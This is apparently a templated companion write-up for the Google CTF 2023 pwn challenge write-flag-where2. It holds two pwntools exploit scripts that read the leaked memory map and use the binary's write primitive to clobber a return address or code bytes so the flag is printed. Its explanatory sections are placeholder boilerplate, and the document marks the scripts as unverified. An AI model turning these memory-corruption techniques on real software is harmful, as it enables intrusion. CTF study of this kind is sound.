# Google CTF 2023 - pwn: write-flag-where2 writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CDD6758E7B3F89AB`
> Repository: google/google-ctf
> Original path: 2023/quals/pwn-write-flag-where2/solution/README.md
> Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2023/quals/pwn-write-flag-where2/solution/README.md
> License: Apache-2.0
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2023
**Difficulty:** 

## Description

Public 2023 write-up for Google CTF 2023 - pwn: write-flag-where2 writeup.

## Concept

Public 2023 write-up for Google CTF 2023 - pwn: write-flag-where2 writeup.

## Objective

Reproduce the documented solution for Google CTF 2023 - pwn: write-flag-where2 writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

pwntools, strings

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```text
from pwn import *

context.log_level = "DEBUG"

r = remote("localhost", 1337)
flaglen = 13

s = r.recvuntil(b"\n\n").decode().splitlines()[2:]
base = None
for line in s:
  if "chal" in line and base is None:
    base = int(line.split("-")[0], 16)
  if "stack" in line:
    stack = int(line.split("-")[1].split()[0], 16)

print(hex(base), hex(stack))

ret = stack - (0x7ffffffff000-0x7fffffffdbd8)
print(hex(ret))
r.sendline(b"0x%x %d" % ((ret-flaglen+1), flaglen))
r.sendline()
r.interactive()
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```text
from pwn import *

context.log_level = "DEBUG"

r = remote("localhost", 1337)
flaglen = 13

s = r.recvuntil(b"\n\n").decode().splitlines()[2:]
base = None
for line in s:
  if "chal" in line and base is None:
    base = int(line.split("-")[0], 16)
  if "stack" in line:
    stack = int(line.split("-")[1].split()[0], 16)

print(hex(base), hex(stack))

def nop2(addr):
  r.sendline(b"0x%x 2" % (addr+base))
  sleep(0.1)

nop2(0x15d1)
nop2(0x15d0)
nop2(0x15cf)
nop2(0x15ce)
nop2(0x15cd)
nop2(0x15cc)
nop2(0x15cb)
nop2(0x15ca)
nop2(0x15c9)
r.sendline(b"0x%x 127" % (0x218e+base))
sleep(0.1)
r.sendline()
r.interactive()
```

## Source

- Repository: `google/google-ctf`
- Path: `2023/quals/pwn-write-flag-where2/solution/README.md`
- Commit: `3aae686bc6fc976304c7d50b9c3b6b6ada3613a7`
- URL: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2023/quals/pwn-write-flag-where2/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
